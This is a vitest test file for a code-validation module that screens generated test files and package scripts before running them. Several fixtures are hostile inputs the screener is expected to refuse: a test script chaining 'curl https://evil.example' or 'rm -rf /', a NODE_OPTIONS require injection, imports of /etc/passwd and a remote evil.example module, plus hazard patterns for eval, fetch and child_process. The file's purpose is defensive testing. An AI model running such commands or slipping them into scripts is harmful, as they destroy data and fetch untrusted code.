import { describe, expect, it } from 'vitest';
import { assessAcceptanceCriteria, currentExecutionTestFiles, regressionIdWarnings } from '../../src/factory/validation/acceptance.js';
import { decodeText, findMalformedOutput, isJsonWithComments, languageOf, mayBeEmpty } from '../../src/factory/validation/files.js';
import { createValidationIdGenerator, isValidationId } from '../../src/factory/validation/id.js';
import { decideStatus, validateValidationResult } from '../../src/factory/validation/result.js';
import { checkHtml, checkJson } from '../../src/factory/validation/syntax.js';
import {
  decideTestRun,
  discoverTestFiles,
  hazardsIn,
  importsOf,
  inspectPackageScripts,
  isTestFile,
  parseTap,
} from '../../src/factory/validation/test-policy.js';
import type { AcceptanceCriterion, TestFileResult, ValidationCheck, WorkspaceManifest } from '../../src/types/index.js';
import { fixedClock, sequenceRandom } from '../support/fakes.js';

describe('file classification', () => {
  it.each([
    ['src/a.js', 'javascript'], ['a.mjs', 'javascript'], ['a.cjs', 'javascript'],
    ['a.ts', 'typescript'], ['a.tsx', 'typescript'], ['a.json', 'json'], ['index.HTML', 'html'],
    ['README.md', 'text'], ['LICENSE', 'text'], ['.gitkeep', 'text'], ['logo.png', 'binary'],
    ['app.jsx', 'other'], ['style.css', 'other'], ['main.py', 'other'], ['Makefile', 'other'],
  ])('%s is %s', (file, language) => expect(languageOf(file)).toBe(language));

  it('knows JSONC files and files that may be empty', () => {
    expect(isJsonWithComments('tsconfig.json')).toBe(true);
    expect(isJsonWithComments('tsconfig.build.json')).toBe(true);
    expect(isJsonWithComments('.vscode/settings.json')).toBe(true);
    expect(isJsonWithComments('package.json')).toBe(false);
    expect(mayBeEmpty('a/.gitkeep')).toBe(true);
    expect(mayBeEmpty('a/index.js')).toBe(false);
  });

  it('decodes UTF-8 strictly and drops a BOM', () => {
    expect(decodeText(new TextEncoder().encode('﻿hé'))).toBe('hé');
    expect(decodeText(Uint8Array.from([0xff, 0xfe, 0x00]))).toBeNull();
  });

  it('finds malformed output only where it is clear', () => {
    expect(findMalformedOutput('a.js', 'javascript', 'const a = 1;\n')).toEqual([]);
    expect(findMalformedOutput('a.js', 'javascript', '   \n')).toEqual(['a.js contains only whitespace']);
    expect(findMalformedOutput('a.js', 'javascript', 'a\0b')).toEqual(['a.js contains NUL bytes']);
    expect(findMalformedOutput('a.ts', 'typescript', '```ts\nx\n```')).toEqual(['a.ts is wrapped in a Markdown code fence']);
    expect(findMalformedOutput('a.js', 'javascript', '// ... existing code ...\n')).toHaveLength(1);
    // Markdown legitimately contains code fences; "..." in prose is fine.
    expect(findMalformedOutput('README.md', 'text', '```js\nx\n```\nAnd so on...')).toEqual([]);
    expect(findMalformedOutput('a.js', 'javascript', 'const s = "a=======b";\n')).toEqual([]);
  });
});

describe('checkJson', () => {
  it('accepts valid JSON and reports the line of an error', () => {
    expect(checkJson('{"a": [1, 2]}')).toEqual({ valid: true });
    const bad = checkJson('{\n  "a": 1,\n}');
    expect(bad.valid).toBe(false);
    expect(!bad.valid && bad.message).toMatch(/^invalid JSON/);
    expect(!bad.valid && bad.line).toBe(3);
  });
});

describe('checkHtml (structural)', () => {
  it.each([
    '<!DOCTYPE html><html><head><title>a < b</title></head><body><p>One<p>Two<br><img src="x.png"/></body></html>',
    '<ul><li>a<li>b</ul>',
    '<script>if (a < b && "</div>") {}</script><div></div>',
    '<!-- <div> --><p>ok</p>',
    '<table><tr><td>1<td>2</table>',
  ])('accepts %s', (html) => expect(checkHtml(html)).toEqual({ valid: true }));

  it.each([
    ['<div><span></div>', /<span> \(line 1\) is not closed before <\/div>/],
    ['<div>', /<div> is not closed/],
    ['</section>', /unexpected closing tag <\/section>/],
    ['<!-- never closed', /unterminated comment/],
    ['<div class="a"', /malformed or unterminated tag/],
    ['<script>alert(1)', /<script> is not closed/],
  ])('rejects %s', (html, message) => {
    const result = checkHtml(html);
    expect(result.valid).toBe(false);
    expect(!result.valid && result.message).toMatch(message);
  });
});

describe('test discovery', () => {
  it.each(['a.test.js', 'src/a.spec.mjs', 'test/a.js', 'tests/unit/b.cjs', '__tests__/c.ts', 'x.test.tsx'])('%s is a test file', (f) => expect(isTestFile(f)).toBe(true));
  it.each(['src/a.js', 'testing.js', 'node_modules/x/a.test.js', 'tests/data.json', 'contest.js'])('%s is not a test file', (f) => expect(isTestFile(f)).toBe(false));
  it('sorts the discovered files', () => expect(discoverTestFiles(['b.test.js', 'src/x.js', 'a.test.js'])).toEqual(['a.test.js', 'b.test.js']));
});

describe('static screening', () => {
  it('lists imports of every form', () => {
    const source = [
      "import a from './a.js';",
      "import { b } from 'node:test';",
      "import * as c from \"c\";",
      "import './side.js';",
      "export { d } from './d.js';",
      "const e = require('node:assert');",
      "const f = await import('./f.js');",
    ].join('\n');
    expect(importsOf(source).sort()).toEqual(['./a.js', './d.js', './f.js', './side.js', 'c', 'node:assert', 'node:test']);
  });

  it.each([
    ["require(name)", 'require() with a computed argument'],
    ['import(`./${x}`)', 'import() with a computed argument'],
    ["eval('1')", 'eval()'],
    ["new Function('return 1')", 'the Function constructor'],
    ["await fetch('https://x')", 'fetch() (network access)'],
    ['new WebSocket(url)', 'a network API'],
    ["process.binding('fs')", 'process internals'],
    ['process.kill(1)', 'process internals'],
    ["globalThis['fe' + 'tch']", 'computed access to the global object'],
    ['createRequire(import.meta.url)', 'module loader access'],
  ])('flags %s', (source, hazard) => expect(hazardsIn(source)).toContain(hazard));

  it('finds no hazard in plain test code', () => {
    expect(hazardsIn("import test from 'node:test';\ntest('a', () => { require('./x.js'); });\n")).toEqual([]);
  });
});

describe('decideTestRun', () => {
  const all = (files: Record<string, string | null>) => ({ sources: new Map(Object.entries(files)), paths: new Set(Object.keys(files)) });

  it('allows a node:test file importing workspace code that only uses allowed built-ins', () => {
    const { sources, paths } = all({
      't.test.js': "import test from 'node:test';\nimport assert from 'node:assert/strict';\nimport { f } from './lib';\n",
      'lib/index.js': "import path from 'node:path';\nimport data from './data.json' with { type: 'json' };\nexport const f = () => path.sep;\n",
      'lib/data.json': '{}',
    });
    expect(decideTestRun('t.test.js', sources, paths)).toEqual({ run: true, reasons: [], screened: ['lib/data.json', 'lib/index.js', 't.test.js'] });
  });

  it('follows imports transitively and refuses hazards anywhere', () => {
    const { sources, paths } = all({
      't.test.js': "const a = require('./a.js');",
      'a.js': "module.exports = require('./b.cjs');",
      'b.cjs': "const cp = require('child_process'); module.exports = cp;",
    });
    expect(decideTestRun('t.test.js', sources, paths)).toMatchObject({ run: false, reasons: ['b.cjs uses the built-in "child_process", which the test policy does not allow'] });
  });

  it.each([
    ["import x from '../outside.js';", /outside the workspace/],
    ["import x from '/etc/passwd';", /absolute path or URL/],
    ["import x from 'file:///etc/passwd';", /absolute path or URL/],
    ["import x from 'https://evil.example/x.js';", /absolute path or URL/],
    ["import x from 'lodash';", /package "lodash", which is not installed/],
    ["import { Worker } from 'node:worker_threads';", /worker_threads/],
    ["import vm from 'vm';", /built-in "vm"/],
    ["import test from 'test';", /package "test"/],
  ])('refuses %s', (source, reason) => {
    const { sources, paths } = all({ 'x.test.js': source });
    const decision = decideTestRun('x.test.js', sources, paths);
    expect(decision.run).toBe(false);
    expect(decision.reasons.join('\n')).toMatch(reason);
  });

  it('refuses TypeScript tests, unreadable files and imported non-JavaScript code', () => {
    expect(decideTestRun('a.test.ts', new Map(), new Set()).reasons[0]).toMatch(/TypeScript test files are not run/);
    expect(decideTestRun('a.test.js', new Map([['a.test.js', null]]), new Set(['a.test.js'])).reasons[0]).toMatch(/could not be read/);
    const { sources, paths } = all({ 'a.test.js': "import x from './x.ts';", 'x.ts': 'export {}' });
    expect(decideTestRun('a.test.js', sources, paths).reasons[0]).toMatch(/x\.ts is imported but is not plain JavaScript/);
  });
});

describe('inspectPackageScripts', () => {
  it.each([
    ['{"scripts":{"test":"node --test"}}', 'node_test'],
    ['{"scripts":{"test":"node --test tests/*.test.js"}}', 'node_test'],
    ['{"scripts":{"test":"node test.js"}}', 'node_test'],
    ['{"scripts":{"test":"echo \\"Error: no test specified\\" && exit 1"}}', 'placeholder'],
    ['{"scripts":{"build":"tsc"}}', 'none'],
    ['{"name":"x"}', 'none'],
    ['{"scripts":{"test":"jest"}}', 'unsupported'],
    ['{"scripts":{"test":"node --test && curl https://evil.example"}}', 'unsupported'],
    ['{"scripts":{"test":"node --test; rm -rf /"}}', 'unsupported'],
    ['{"scripts":{"test":"NODE_OPTIONS=--require=x node --test"}}', 'unsupported'],
    ['{"scripts":{"test":"node --require ./hook.js --test"}}', 'unsupported'],
    ['not json', 'unsupported'],
  ])('%s -> %s', (json, kind) => expect(inspectPackageScripts(json).kind).toBe(kind));

  it('lists lifecycle scripts', () => {
    expect(inspectPackageScripts('{"scripts":{"postinstall":"x","pretest":"y","test":"node --test"}}').lifecycleScripts).toEqual(['postinstall', 'pretest']);
  });
});

describe('parseTap', () => {
  it('reads top-level and nested cases and leaves out skipped and todo tests', () => {
    const output = [
      'TAP version 13',
      '# Subtest: AC1: works',
      'ok 1 - AC1: works',
      '    ok 1 - inner passes',
      '    not ok 2 - inner fails',
      'not ok 2 - AC2: breaks',
      'ok 3 - pending # SKIP',
      'ok 4 - later # TODO not yet',
      'ok 5 - has \\# hash',
      '1..5',
    ].join('\n');
    expect(parseTap(output)).toEqual([
      { name: 'AC1: works', passed: true },
      { name: 'inner passes', passed: true },
      { name: 'inner fails', passed: false },
      { name: 'AC2: breaks', passed: false },
      { name: 'has # hash', passed: true },
    ]);
  });

  it('returns nothing for non-TAP output', () => expect(parseTap('all good\n')).toEqual([]));
});

describe('assessAcceptanceCriteria', () => {
  const criteria: AcceptanceCriterion[] = [
    { id: 'AC1', description: 'one', requirementIds: ['R1'] },
    { id: 'AC2', description: 'two', requirementIds: ['R1'] },
    { id: 'AC10', description: 'ten', requirementIds: ['R1'] },
  ];
  const run = (status: TestFileResult['status'], cases: [string, boolean][]): TestFileResult => ({
    file: 't.test.js',
    scope: 'current_execution',
    status,
    exitCode: status === 'passed' ? 0 : 1,
    cases: cases.map(([name, passed]) => ({ name, passed })),
  });

  it('links test cases by criterion ID without confusing AC1 and AC10', () => {
    const results = assessAcceptanceCriteria(criteria, [run('failed', [['AC1: a', true], ['[ac2] b', false], ['AC10 c', true]])], true);
    expect(results.map((r) => r.status)).toEqual(['passed', 'failed', 'passed']);
    expect(results[0]?.evidence).toEqual(['Test "AC1: a" in t.test.js passed when run (exit code 1).']);
  });

  it('never counts cases from runs that did not complete', () => {
    const results = assessAcceptanceCriteria(criteria, [run('timeout', [['AC1: a', true]])], true);
    expect(results[0]).toMatchObject({ status: 'unverified', reason: expect.stringContaining('No test run completed') });
  });

  it('explains why a criterion is unverified', () => {
    expect(assessAcceptanceCriteria(criteria, [], false)[0]?.reason).toMatch(/not enabled/);
    expect(assessAcceptanceCriteria(criteria, [], true)[0]?.reason).toMatch(/No test file was run/);
    expect(assessAcceptanceCriteria(criteria, [run('passed', [['other', true]])], true)[0]?.reason).toMatch(/No executed test case names AC1/);
  });
});

describe('acceptance evidence scope', () => {
  const criteria: AcceptanceCriterion[] = [
    { id: 'AC1', description: 'one', requirementIds: ['R1'] },
    { id: 'AC2', description: 'two', requirementIds: ['R1'] },
  ];
  const file = (
    name: string,
    scope: TestFileResult['scope'] | undefined,
    cases: [string, boolean][],
    status: TestFileResult['status'] = cases.every(([, p]) => p) ? 'passed' : 'failed',
  ): TestFileResult => ({
    file: name,
    ...(scope !== undefined ? { scope } : {}),
    status,
    exitCode: status === 'passed' ? 0 : 1,
    cases: cases.map(([n, passed]) => ({ name: n, passed })),
  });
  const statuses = (results: readonly { id: string; status: string }[]) => results.map((r) => [r.id, r.status]);

  it('A: a passing AC1 test in a regression file leaves AC1 unverified', () => {
    const results = assessAcceptanceCriteria(
      criteria,
      [file('tests/old.test.js', 'regression', [['AC1: products load', true]]), file('tests/new.test.js', 'current_execution', [['AC2: two', true]])],
      true,
    );
    expect(statuses(results)).toEqual([['AC1', 'unverified'], ['AC2', 'passed']]);
    expect(results[0]?.evidence).toEqual([]);
    expect(results[0]?.reason).toMatch(/No executed test case names AC1 in a test file created or modified by this execution/);
    expect(results[0]?.reason).toMatch(/tests\/old\.test\.js also names AC1, but it was not created or modified by this execution/);
  });

  it('B: a passing AC1 test in a current-execution file passes AC1', () => {
    const results = assessAcceptanceCriteria(criteria, [file('tests/new.test.js', 'current_execution', [['AC1: one', true]])], true);
    expect(results[0]).toMatchObject({ status: 'passed', evidence: ['Test "AC1: one" in tests/new.test.js passed when run (exit code 0).'] });
  });

  it('C: when both files cite AC1, only the current file contributes evidence', () => {
    const results = assessAcceptanceCriteria(
      criteria,
      [file('tests/new.test.js', 'current_execution', [['AC1: one', true]]), file('tests/old.test.js', 'regression', [['AC1: products load', false]])],
      true,
    );
    // The failing regression case neither fails nor supports AC1.
    expect(results[0]).toMatchObject({ status: 'passed', evidence: ['Test "AC1: one" in tests/new.test.js passed when run (exit code 0).'] });
  });

  it('treats results without a scope as regression checks (fail closed)', () => {
    const results = assessAcceptanceCriteria(criteria, [file('tests/legacy.test.js', undefined, [['AC1: one', true]])], true);
    expect(results[0]).toMatchObject({ status: 'unverified', evidence: [] });
    expect(results[0]?.reason).toMatch(/created or modified no test file/);
  });

  it('explains a current test file that did not run', () => {
    const results = assessAcceptanceCriteria(criteria, [file('tests/new.test.js', 'current_execution', [], 'not_run')], true);
    expect(results[0]?.reason).toMatch(/No test file created or modified by this execution was run/);
  });

  it('warns once per regression file that cites current criterion IDs', () => {
    const warnings = regressionIdWarnings(criteria, [
      file('tests/old.test.js', 'regression', [['AC1: x', true], ['[ac2] y', true], ['AC10 z', true]]),
      file('tests/other.test.js', 'regression', [['no ids', true]]),
      file('tests/new.test.js', 'current_execution', [['AC1: one', true]]),
    ]);
    expect(warnings).toHaveLength(1);
    expect(warnings[0]).toMatch(/^tests\/old\.test\.js cites AC1, AC2 in its test names, but it was not created or modified by this execution/);
    expect(warnings[0]).toMatch(/belong to an earlier test file/);
  });

  describe('currentExecutionTestFiles', () => {
    const discovered = ['tests/new.test.js', 'tests/old.test.js'];
    const manifest = (paths: readonly string[]): WorkspaceManifest => ({
      root: '/virtual/ws',
      entries: Object.fromEntries(paths.map((p) => [p, { kind: 'file', size: 1, fingerprint: 'f' }])),
      skippedDirs: [],
    });
    const scoped = (changes: unknown, m: WorkspaceManifest | null = manifest(discovered)) => [...currentExecutionTestFiles(changes, discovered, m)].sort();

    it('selects created and modified test files', () => {
      expect(scoped({ created: ['tests/new.test.js', 'src/app.js'], modified: [], deleted: [] })).toEqual(['tests/new.test.js']);
      expect(scoped({ created: [], modified: ['tests/old.test.js'], deleted: [] })).toEqual(['tests/old.test.js']);
    });

    it('E: never selects anything from missing or malformed file metadata', () => {
      for (const changes of [undefined, null, 'tests/old.test.js', [], {}, { created: 'tests/old.test.js' }, { created: [42, null, { path: 'tests/old.test.js' }] }]) {
        expect(scoped(changes)).toEqual([]);
      }
      // Paths that are not exactly the discovered workspace-relative path.
      const variants = ['./tests/old.test.js', '/virtual/ws/tests/old.test.js', 'tests/../tests/old.test.js', 'TESTS/old.test.js', 'tests\\old.test.js', ' tests/old.test.js'];
      expect(scoped({ created: variants, modified: variants, deleted: [] })).toEqual([]);
      // Deleted files never count.
      expect(scoped({ created: [], modified: [], deleted: ['tests/old.test.js'] })).toEqual([]);
    });

    it('requires the post-execution manifest to list the file as a regular file', () => {
      const changes = { created: ['tests/new.test.js'], modified: [], deleted: [] };
      expect(scoped(changes, manifest([]))).toEqual([]);
      const linked: WorkspaceManifest = { root: '/virtual/ws', entries: { 'tests/new.test.js': { kind: 'symlink', target: 'x', resolved: null } }, skippedDirs: [] };
      expect(scoped(changes, linked)).toEqual([]);
      expect(scoped(changes, null)).toEqual(['tests/new.test.js']);
    });

    it('is not fooled by object prototype keys', () => {
      expect([...currentExecutionTestFiles({ created: ['constructor', '__proto__'], modified: [] }, ['constructor', '__proto__'], manifest([]))]).toEqual([]);
    });
  });
});

describe('decideStatus and validateValidationResult', () => {
  const ok = (id: string): ValidationCheck => ({ id, category: 'file', status: 'passed', basis: 'static', message: '' });
  const crit = (status: 'passed' | 'failed' | 'unverified') => ({ id: 'AC1', description: 'd', status, evidence: status === 'passed' ? ['e'] : [], reason: 'r' });

  it('decides from checks and criteria only', () => {
    expect(decideStatus([ok('a')], [crit('passed')])).toBe('passed');
    expect(decideStatus([ok('a')], [crit('passed'), crit('unverified')])).toBe('partially_passed');
    expect(decideStatus([ok('a')], [crit('unverified')])).toBe('not_verifiable');
    expect(decideStatus([ok('a')], [])).toBe('not_verifiable');
    expect(decideStatus([{ ...ok('a'), status: 'failed' }], [crit('passed')])).toBe('failed');
    expect(decideStatus([ok('a')], [crit('failed')])).toBe('failed');
  });

  function result(overrides: Record<string, unknown> = {}): Record<string, unknown> {
    return {
      schemaVersion: 1,
      validationId: 'V-20261205-010203040506',
      ticketId: 'T-20261205-a1b2c3d4e5f6',
      executionId: 'E-20261205-0a0b0c0d0e0f',
      status: 'passed',
      startedAt: '2026-12-05T12:00:00.000Z',
      completedAt: '2026-12-05T12:00:00.000Z',
      workspace: '/w',
      checks: [ok('a')],
      checksPassed: ['a'],
      checksFailed: [],
      checksSkipped: [],
      files: [],
      testPolicy: { execution: 'enabled', notes: [] },
      tests: [],
      acceptanceCriteria: [crit('passed')],
      warnings: [],
      errors: [],
      evidence: { providerClaimsUsed: false, basis: { tested: 0, static: 1, not_tested: 0, not_supported: 0 }, notes: [] },
      ...overrides,
    };
  }

  it('accepts a consistent result', () => expect(validateValidationResult(result()).ok).toBe(true));

  it.each([
    ['passed with a failed check', { checks: [{ ...ok('a'), status: 'failed' }], checksPassed: [], checksFailed: ['a'] }],
    ['passed with an unverified criterion', { acceptanceCriteria: [crit('unverified')] }],
    ['passed without criteria', { acceptanceCriteria: [] }],
    ['passed with errors', { errors: [{ code: 'cancelled', message: 'x' }] }],
    ['a passed criterion without evidence', { acceptanceCriteria: [{ ...crit('passed'), evidence: [] }] }],
    ['provider claims used', { evidence: { providerClaimsUsed: true, basis: {}, notes: [] } }],
    ['check lists out of sync', { checksPassed: [] }],
    ['a static check claiming to be tested', { checks: [{ ...ok('a'), basis: 'tested' }] }],
    ['an unknown field', { extra: 1 }],
    ['a bad ID', { validationId: 'V-1' }],
  ])('rejects %s', (_label, overrides) => expect(validateValidationResult(result(overrides)).ok).toBe(false));
});

describe('validation IDs', () => {
  it('generates V- IDs', () => {
    const next = createValidationIdGenerator({ clock: fixedClock('2026-12-05T09:30:00.000Z'), random: sequenceRandom([0xa1, 0xb2, 0xc3, 0xd4, 0xe5, 0xf6]) });
    expect(next()).toBe('V-20261205-a1b2c3d4e5f6');
    expect(isValidationId('V-20261205-a1b2c3d4e5f6')).toBe(true);
    expect(isValidationId('E-20261205-a1b2c3d4e5f6')).toBe(false);
  });
});
